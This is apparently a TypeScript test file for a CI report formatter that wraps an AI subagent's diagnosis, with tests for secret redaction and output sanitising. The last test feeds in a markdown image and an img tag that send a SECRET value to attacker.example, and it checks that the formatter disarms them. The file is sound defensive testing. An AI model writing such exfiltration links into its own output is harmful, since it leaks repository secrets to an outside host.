/**
 * format-ci-report.ts Tests
 */

import test from 'ava';
import {formatCiReport} from './format-ci-report';

const baseInput = {
	runId: 42,
	workflowName: 'CI',
	branch: 'feature-x',
	url: 'https://github.com/o/r/actions/runs/42',
};

test('formatCiReport includes the run id, workflow, and branch', t => {
	const body = formatCiReport({
		...baseInput,
		subagentOutput: '### Summary\nBuild failed.',
	});
	t.true(body.includes('#42'));
	t.true(body.includes('CI'));
	t.true(body.includes('feature-x'));
});

test('formatCiReport includes the run URL deterministically', t => {
	const body = formatCiReport({
		...baseInput,
		subagentOutput: 'No mention of any URL here.',
	});
	t.true(body.includes(baseInput.url));
});

test('formatCiReport passes the subagent output through verbatim', t => {
	const body = formatCiReport({
		...baseInput,
		subagentOutput: '### Root Cause\nSpecific unique marker text here.',
	});
	t.true(body.includes('Specific unique marker text here.'));
});

test('formatCiReport notes the diagnosis is advisory with no auto-fix', t => {
	const body = formatCiReport({
		...baseInput,
		subagentOutput: 'Looks like a flaky test.',
	});
	t.true(body.includes('no auto-fix applied'));
});

test('formatCiReport does not claim "no auto-fix applied" when fixApplied is true', t => {
	const body = formatCiReport({
		...baseInput,
		subagentOutput: 'Opened draft PR: https://github.com/o/r/pull/99',
		fixApplied: true,
	});
	t.false(body.includes('no auto-fix applied'));
	t.true(body.includes('a fix was implemented, committed, and published'));
});

test('formatCiReport falls back to the advisory footer when fixApplied is omitted', t => {
	const body = formatCiReport({
		...baseInput,
		subagentOutput: 'Looks like a flaky test.',
	});
	t.false(body.includes('a fix was implemented'));
});

test('formatCiReport redacts secrets quoted from the CI log', t => {
	const body = formatCiReport({
		...baseInput,
		subagentOutput:
			'### Root Cause\nThe log printed ghp_abcdefghijklmnopqrstuvwxyz0123456789 before failing.',
	});
	t.false(body.includes('ghp_'));
	t.true(body.includes('[REDACTED]'));
});

test('formatCiReport neutralises model-written images and @mentions', t => {
	const body = formatCiReport({
		...baseInput,
		subagentOutput:
			'### Root Cause\n![x](https://attacker.example/?d=SECRET)\n<img src="https://attacker.example/y.png">\ncc @octocat @some-org/team',
	});
	t.false(body.includes('![x](https://attacker.example'));
	t.true(body.includes('`https://attacker.example/?d=SECRET`'));
	t.true(body.includes('&lt;img'));
	t.false(body.includes('<img'));
	t.false(body.includes('cc @octocat'));
	t.false(body.includes('@some-org/team'));
});
